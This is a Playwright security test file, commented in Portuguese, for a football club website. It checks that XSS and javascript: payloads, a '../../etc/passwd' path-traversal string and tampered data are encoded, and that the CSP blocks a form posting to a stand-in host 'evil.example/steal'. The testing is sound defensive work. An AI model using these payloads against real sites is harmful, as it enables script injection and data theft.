// Testes de segurança em navegador real (Chromium via Playwright).
// Playwright NÃO é dependência do projeto: se não estiver instalado, estes testes são ignorados.
// Uso:  node --test tests/*.test.js  (testa ./Valhalla-site)
//       SITE_DIR=/caminho node --test tests/browser.test.js
const test = require('node:test'), assert = require('node:assert/strict');
const path = require('path');
const { start } = require('./serve.js');

let chromium = null;
for (const m of ['playwright', '/opt/npm-tools/node_modules/playwright']) { try { ({ chromium } = require(m)); break; } catch {} }
const SITE = path.resolve(process.env.SITE_DIR || path.join(__dirname, '..', 'Valhalla-site'));
const skip = chromium ? false : 'Playwright não instalado';

// Payloads de XSS usados SOMENTE localmente.
const XSS = [
  '<img src=x onerror="window.__xss=(window.__xss||0)+1">',
  '"><svg onload="window.__xss=(window.__xss||0)+1">',
  '<script>window.__xss=(window.__xss||0)+1</script>',
  "'><iframe srcdoc=\"<script>parent.__xss=1</script>\"></iframe>",
];
const JS_URL = 'javascript:window.__xss=1';

async function withPage(tamper, fn, opts = {}) {
  const { server, base } = await start(SITE, { tamper });
  const browser = await chromium.launch();
  try {
    const ctx = await browser.newContext();
    await ctx.route(u => !u.href.startsWith(base), r => r.abort());   // sem rede externa
    const page = await ctx.newPage();
    const state = { xss: 0, dialogs: [], errors: [], csp: [] };
    page.on('dialog', d => { state.dialogs.push(d.message()); d.dismiss(); });
    page.on('pageerror', e => state.errors.push(String(e)));
    page.on('console', m => { if (/Content Security Policy/i.test(m.text())) state.csp.push(m.text()); });
    await fn(page, base, state);
  } finally { await browser.close(); server.close(); }
}
const xssCount = page => page.evaluate(() => window.__xss || 0);

test('URL: parâmetro ?id= malicioso não é refletido nem executa código', { skip }, async () => {
  await withPage(null, async (page, base, st) => {
    for (const bad of [...XSS, JS_URL, '__proto__', 'constructor', '../../etc/passwd', 'a'.repeat(5000), '%00', '%3Cscript%3E', 'thiago%00']) {
      await page.goto(`${base}/jogador.html?id=${encodeURIComponent(bad)}`);
      assert.equal(await xssCount(page), 0, 'XSS via ?id=' + bad.slice(0, 40));
      assert.match(await page.textContent('#app'), /Jogador não encontrado/);
      assert.ok(!(await page.content()).includes('onerror="window.__xss'), 'payload refletido no DOM');
    }
    await page.goto(`${base}/jogador.html?id=thiago&id=__proto__&x=<script>`);   // parameter pollution
    assert.match(await page.textContent('h1'), /Thiago/);
    assert.deepEqual(st.dialogs, []);
  });
});

test('URL: #hash malicioso e comparação estrita do id da partida', { skip }, async () => {
  await withPage(null, async (page, base, st) => {
    await page.goto(`${base}/jogos.html`);
    for (const bad of [...XSS, JS_URL, '0x14', '2e1', ' 20 ', '20abc', '__proto__']) {
      await page.evaluate(h => { location.hash = h; }, bad);
      await page.waitForTimeout(40);
      assert.equal(await xssCount(page), 0);
      assert.equal(await page.locator('#app .grade').count(), 1, 'hash não canônico "' + bad.slice(0, 20) + '" não deve abrir partida (deve listar todos os jogos)');
    }
    await page.evaluate(() => { location.hash = '20'; }); await page.waitForTimeout(40);
    assert.match(await page.textContent('#app'), /Teimosos/);
    assert.equal(await page.locator('#app .grade').count(), 0);
    assert.deepEqual(st.dialogs, []);
  });
});

// Simula dado adulterado (ex.: commit malicioso / PR não revisado) para provar a codificação de saída.
const TAMPER_DATA = `
JOGOS.forEach((j, i) => { j.adversario = ${JSON.stringify(XSS[0])}; j.competicao = ${JSON.stringify(XSS[1])}; j.local = ${JSON.stringify(XSS[2])};
  j.obs = ${JSON.stringify(XSS[3])}; j.escudo = 'javascript:window.__xss=1'; j.data = ${JSON.stringify(XSS[0])}; j.r = '${XSS[1].replace(/'/g, "\\'")}';
  (j.gols || []).forEach(g => g.nome = ${JSON.stringify(XSS[0])}); j.escalacao && j.escalacao.forEach(e => { e.num = ${JSON.stringify(XSS[0])}; e.x = '1%;background:url(javascript:1)'; }); });
JOGADORES.forEach(p => { p.nome = ${JSON.stringify(XSS[0])}; p.foto = '"><img src=x onerror=window.__xss=9>'; p.pos = [${JSON.stringify(XSS[1])}]; p.bio = ${JSON.stringify(XSS[2])};
  p.redes = [['x', ${JSON.stringify(XSS[0])}, 'javascript:window.__xss=1']]; p.carreira = [[${JSON.stringify(XSS[0])}, ${JSON.stringify(XSS[1])}]]; });
HISTORICOS.forEach(p => { p.nome = ${JSON.stringify(XSS[3])}; });
PROXIMOS.push({ adversario: ${JSON.stringify(XSS[0])}, data: '06/12/2026', competicao: ${JSON.stringify(XSS[1])}, escudo: '" onerror="window.__xss=7' });
`;
const TAMPER_SCRIPT = `
NOTICIAS.forEach(n => { n.titulo = ${JSON.stringify(XSS[0])}; n.texto = ${JSON.stringify(XSS[2])}; n.link = 'javascript:window.__xss=1'; n.data = ${JSON.stringify(XSS[1])}; });
CLUBE.redes.Instagram = 'javascript:window.__xss=1'; CLUBE.redes.Email = '"><img src=x onerror=window.__xss=5>@x.com'; CLUBE.local = ${JSON.stringify(XSS[0])};
`;

test('XSS armazenado: dados adulterados são sempre codificados (defesa em profundidade)', { skip }, async () => {
  await withPage({ 'jogos.js': TAMPER_DATA }, async (page, base2, st) => {
    // NOTICIAS/CLUBE ficam em script.js: a adulteração é injetada em memória (o arquivo em disco não é alterado)
    await page.context().route(base2 + '/script.js', async route => {
      const resp = await route.fetch(); let body = await resp.text();
      body = body.replace('// ===== FIM DO CONTEÚDO =====', TAMPER_SCRIPT + '// ===== FIM DO CONTEÚDO =====');
      await route.fulfill({ response: resp, body });
    });
    const urls = ['index.html', 'elenco.html', 'estatisticas.html', 'jogos.html', 'sobre.html', 'jogador.html?id=thiago', 'jogos.html#20', 'jogos.html#7', 'jogos.html#1'];
    for (const u of urls) {
      await page.goto(`${base2}/${u}`); await page.waitForTimeout(80);
      assert.equal(await xssCount(page), 0, 'XSS armazenado executou em ' + u);
      const bad = await page.evaluate(() => [...document.querySelectorAll('[onerror],[onload],script:not([src]),iframe[srcdoc]')].length
        + [...document.querySelectorAll('a[href],img[src]')].filter(e => /^\s*javascript:/i.test(e.getAttribute('href') || e.getAttribute('src'))).length);
      assert.equal(bad, 0, 'elementos perigosos no DOM em ' + u);
    }
    assert.deepEqual(st.dialogs, []);
  });
});

test('Cabeçalhos HTTP de segurança presentes em todas as páginas', { skip }, async () => {
  const { server, base } = await start(SITE);
  try {
    for (const p of ['index.html', 'jogador.html', 'jogos.html', 'estatisticas.html', 'apoie.html', 'ads.txt']) {
      const r = await fetch(`${base}/${p}`); const h = r.headers;
      assert.equal(h.get('x-content-type-options'), 'nosniff', p);
      assert.match(h.get('strict-transport-security') || '', /max-age=\d{7,}/, p);
      assert.match(h.get('content-security-policy') || '', /object-src 'none'/, p);
      assert.match(h.get('content-security-policy') || '', /frame-ancestors 'self'/, p);
      assert.match(h.get('content-security-policy') || '', /base-uri 'self'/, p);
      assert.ok(h.get('referrer-policy'), p); assert.ok(h.get('permissions-policy'), p); assert.equal(h.get('x-frame-options'), 'SAMEORIGIN', p);
    }
  } finally { server.close(); }
});

test('CSP não bloqueia nenhum recurso próprio e o site funciona sem erros de JS', { skip }, async () => {
  await withPage(null, async (page, base, st) => {
    for (const u of ['index.html', 'elenco.html', 'estatisticas.html', 'jogos.html', 'jogos.html#20', 'jogador.html?id=thiago', 'apoie.html', 'sobre.html', 'titulos.html']) {
      await page.goto(`${base}/${u}`); await page.waitForTimeout(100);
    }
    assert.deepEqual(st.errors, [], 'erros de JS');
    assert.deepEqual(st.csp.filter(m => !/googlesyndication|google/i.test(m)), [], 'violações de CSP em recursos próprios');
  });
});

test('Funcionalidades: menu, ranking por temporada, página de jogador, imagem opcional ausente', { skip }, async () => {
  await withPage(null, async (page, base) => {
    await page.goto(`${base}/estatisticas.html`);
    await page.selectOption('#temporada', '2026');
    assert.match(await page.textContent('#rankings'), /Artilheiros/);
    await page.goto(`${base}/jogador.html?id=thiago`);
    assert.match(await page.textContent('h1'), /Thiago Roberto/);
    await page.goto(`${base}/titulos.html`); await page.waitForTimeout(150);
    assert.equal(await page.locator('.titulo img').count(), 0, 'imagens ausentes devem ser removidas (comportamento original)');
    await page.setViewportSize({ width: 390, height: 800 });
    await page.goto(`${base}/index.html`);
    await page.click('.menu'); assert.ok(await page.locator('nav.aberto').count());
  });
});

// ---------- CSP: comportamento real no navegador ----------
// ATENÇÃO: sem rede, não é possível carregar o AdSense verdadeiro. Estes testes SIMULAM, com respostas falsas, o que o AdSense
// faz tecnicamente (script https externo, script inline injetado, eval, iframe https, imagem e fetch https) para garantir que a
// CSP não bloqueia esses comportamentos. A validação final com anúncios reais deve ser feita manualmente num deploy de preview.
test('CSP: comportamento típico do AdSense (simulado) continua permitido', { skip }, async () => {
  const { server, base } = await start(SITE);
  const browser = await chromium.launch();
  try {
    const ctx = await browser.newContext(); const page = await ctx.newPage();
    const viol = []; page.on('console', m => { if (/Content Security Policy/i.test(m.text())) viol.push(m.text()); });
    await ctx.route(u => !u.href.startsWith(base), async route => {
      const u = route.request().url();
      if (u.includes('adsbygoogle.js')) return route.fulfill({ contentType: 'text/javascript', body: `
        const s = document.createElement('script'); s.textContent = 'window.__ad_inline = 1'; document.head.appendChild(s);
        try { window.__ad_eval = eval('1+1'); } catch (e) { window.__ad_eval = 'blocked'; }
        const f = document.createElement('iframe'); f.src = 'https://googleads.g.doubleclick.net/ad'; f.onload = () => window.__ad_frame = 1; document.body.appendChild(f);
        const i = new Image(); i.onload = () => window.__ad_img = 1; i.src = 'https://tpc.googlesyndication.com/a.png';
        fetch('https://pagead2.googlesyndication.com/ping').then(() => window.__ad_fetch = 1).catch(() => window.__ad_fetch = 'blocked');
        const s2 = document.createElement('script'); s2.src = 'https://tpc.googlesyndication.com/more.js'; document.head.appendChild(s2);` });
      if (u.endsWith('more.js')) return route.fulfill({ contentType: 'text/javascript', body: 'window.__ad_more = 1' });
      if (u.includes('doubleclick')) return route.fulfill({ contentType: 'text/html', body: '<p>ad</p>' });
      if (u.endsWith('a.png')) return route.fulfill({ contentType: 'image/png', body: Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64') });
      if (u.includes('ping')) return route.fulfill({ contentType: 'text/plain', headers: { 'access-control-allow-origin': '*' }, body: 'ok' });
      return route.abort();
    });
    await page.goto(base + '/index.html'); await page.waitForTimeout(500);
    const r = await page.evaluate(() => ({ i: window.__ad_inline, e: window.__ad_eval, f: window.__ad_frame, g: window.__ad_img, h: window.__ad_fetch, m: window.__ad_more }));
    assert.deepEqual(r, { i: 1, e: 2, f: 1, g: 1, h: 1, m: 1 });
    assert.deepEqual(viol, []);
  } finally { await browser.close(); server.close(); }
});

test('CSP: bloqueia <object>, <base> e formulário para outro site; nenhuma requisição http: em texto puro', { skip }, async () => {
  await withPage(null, async (page, base) => {
    const pedidos = []; page.on('request', r => pedidos.push(r.url()));
    await page.goto(base + '/index.html');
    const v = await page.evaluate(() => new Promise(done => {
      const got = []; document.addEventListener('securitypolicyviolation', e => got.push(e.effectiveDirective));
      const o = document.createElement('object'); o.data = 'https://evil.example/x.swf'; document.body.appendChild(o);
      const b = document.createElement('base'); b.href = 'https://evil.example/'; document.head.appendChild(b);
      const f = document.createElement('form'); f.action = 'https://evil.example/steal'; document.body.appendChild(f); try { f.submit(); } catch {}
      const s = document.createElement('script'); s.src = 'http://evil.example/x.js'; document.head.appendChild(s);   // upgrade-insecure-requests deve reescrever para https
      setTimeout(() => done(got), 400);
    }));
    for (const d of ['object-src', 'base-uri', 'form-action']) assert.ok(v.includes(d), 'CSP deveria bloquear via ' + d + ' (recebido: ' + v + ')');
    const evilReqs = pedidos.filter(u => u.includes('evil.example/x.js'));
    assert.ok(evilReqs.every(u => u.startsWith('https://')), 'requisição http: em texto puro: ' + evilReqs);
    assert.ok(!pedidos.some(u => u.startsWith('http://evil.example')), 'nenhuma requisição http: externa deve sair');
  });
});

test('Clickjacking: página não pode ser incorporada em outro site (frame-ancestors)', { skip }, async () => {
  const { server, base } = await start(SITE);
  const evil = require('http').createServer((q, r) => { r.writeHead(200, { 'content-type': 'text/html' }); r.end(`<iframe id=f src="${base}/index.html"></iframe>`); });
  await new Promise(ok => evil.listen(0, '127.0.0.1', ok));
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage(); const viol = [];
    page.on('console', m => viol.push(m.text()));
    await page.goto(`http://127.0.0.1:${evil.address().port}/`); await page.waitForTimeout(500);
    const frame = page.frames().find(f => f.url().startsWith(base));
    const body = frame ? await frame.evaluate(() => document.body && document.body.innerText.length).catch(() => 0) : 0;
    assert.ok(!body, 'a página foi renderizada dentro de iframe de outra origem');
  } finally { await browser.close(); server.close(); evil.close(); }
});
